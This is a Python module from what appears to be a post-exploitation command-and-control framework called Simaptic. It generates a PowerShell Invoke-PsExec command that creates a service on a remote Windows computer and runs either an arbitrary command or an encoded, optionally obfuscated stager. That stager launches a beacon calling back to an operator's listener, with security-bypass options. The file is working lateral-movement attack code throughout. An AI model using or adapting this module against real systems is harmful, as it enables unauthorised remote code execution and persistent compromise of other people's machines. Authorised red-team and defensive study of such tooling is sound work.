from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # staging options
        listener_name = params["Listener"]
        agent_language = params["Language"]
        computer_name = params["ComputerName"]
        service_name = params["ServiceName"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        command = params["Command"]
        result_file = params["ResultFile"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        script_end = ""
        if command != "":
            # executing a custom command on the remote machine
            customCmd = "%COMSPEC% /C start /b " + command.replace('"', '\\"')
            script_end += f'Invoke-PsExec -ComputerName {computer_name} -ServiceName "{service_name}" -Command "{customCmd}"'

            if result_file != "":
                # Store the result in a file
                script_end += f' -ResultFile "{result_file}"'

        elif not context.main_menu.listenersv2.get_active_listener_by_name(
            listener_name
        ):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        else:
            # generate the PowerShell one-liner with all of the proper options set

            if agent_language in ["csharp", "ironpython"]:
                launcher = context.main_menu.stagergenv2.generate_exe_oneliner_routed(
                    language=agent_language,
                    obfuscate=launcher_obfuscate,
                    obfuscation_command=launcher_obfuscate_command,
                    encode=True,
                    listener_name=listener_name,
                )
            elif agent_language == "go":
                launcher = (
                    context.main_menu.stagergenv2.generate_go_exe_oneliner_routed(
                        language=agent_language,
                        listener_name=listener_name,
                        encode=True,
                        obfuscate=launcher_obfuscate,
                        obfuscation_command=launcher_obfuscate_command,
                    )
                )
            elif agent_language == "powershell":
                launcher = context.main_menu.stagergenv2.generate_launcher(
                    listener_name=listener_name,
                    language=agent_language,
                    encode=True,
                    obfuscate=launcher_obfuscate,
                    obfuscation_command=launcher_obfuscate_command,
                    user_agent=user_agent,
                    proxy=proxy,
                    proxy_creds=proxy_creds,
                    bypasses=params["Bypasses"],
                )
            else:
                # with strict options this shouldn't be reached but ensures no silent failures
                raise ModuleValidationException(
                    "Invalid language for Simaptic beacon selected"
                )

            if launcher == "":
                raise ModuleValidationException("Error in launcher generation.")

            stager_cmd = (
                "%COMSPEC% /C start /b C:\\Windows\\System32\\WindowsPowershell\\v1.0\\"
                + launcher
            )
            script_end += f'Invoke-PsExec -ComputerName {computer_name} -ServiceName "{service_name}" -Command "{stager_cmd}"'

        outputf = params.get("OutputFunction", "Out-String")
        script_end += (
            f" | {outputf} | "
            + '%{$_ + "`n"};"`n'
            + str(context.module.name.split("/")[-1])
            + ' completed!"'
        )

        return context.finish(script_end)
